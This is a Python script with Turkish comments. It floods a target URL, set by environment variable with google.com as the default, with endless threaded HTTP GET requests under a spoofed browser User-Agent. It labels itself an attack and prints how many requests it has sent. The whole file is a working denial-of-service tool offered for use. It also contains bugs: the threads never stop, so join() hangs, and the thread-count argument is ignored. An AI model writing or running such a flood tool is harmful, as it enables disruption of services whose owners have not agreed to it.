import requests
import threading
import time
import sys
import os

# Hedef URL'yi ortam değişkeninden alıyoruz
TARGET_URL = os.getenv('TARGET_URL', 'https://www.google.com')

# Thread sayısını ortam değişkeninden alıyoruz
NUM_THREADS = int(os.getenv('THREADS', '10'))

# Global sayaç (kaç istek yapıldığını görmek için)
request_count = 0
lock = threading.Lock()

def send_request():
    """
    Tek bir thread tarafından çalıştırılacak istek fonksiyonu.
    """
    global request_count
    while True:
        try:
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            }
            # GET isteği gönderiyoruz. 
            response = requests.get(TARGET_URL, headers=headers, timeout=2)
            
            # Başarılı ise sayacı artır
            with lock:
                request_count += 1
                
        except Exception:
            pass

def start_attack(duration_seconds):
    """
    Belirtilen süre boyunca thread'leri başlatır.
    """
    threads = []
    print(f"[+] Saldırı başlatılıyor: {TARGET_URL}")
    print(f"[+] Thread sayısı: {NUM_THREADS}")
    print(f"[+] Süre: {duration_seconds} saniye")
    print("[+] Saldırı başladı!")

    for i in range(NUM_THREADS):
        t = threading.Thread(target=send_request)
        t.start()
        threads.append(t)

    # Her 10 saniyede bir durumu yazdır
    start_time = time.time()
    while time.time() - start_time < duration_seconds:
        time.sleep(10)
        with lock:
            current_count = request_count
        print(f"[+] Şu ana kadar gönderilen istek: {current_count}")

    # Süre dolduğunda thread'leri temizle
    print("[+] Saldırı süresi doldu. Thread'ler durduruluyor...")
    for t in threads:
        t.join()
    
    with lock:
        final_count = request_count
    print(f"[+] Toplam gönderilen istek: {final_count}")
    print("[+] İşlem tamamlandı.")

if __name__ == "__main__":
    # Süreyi ve thread sayısını komut satırından al
    if len(sys.argv) > 1:
        duration = int(sys.argv[1])
    else:
        duration = 60
    
    if len(sys.argv) > 2:
        threads = int(sys.argv[2])
    else:
        threads = 10
        
    start_attack(duration)
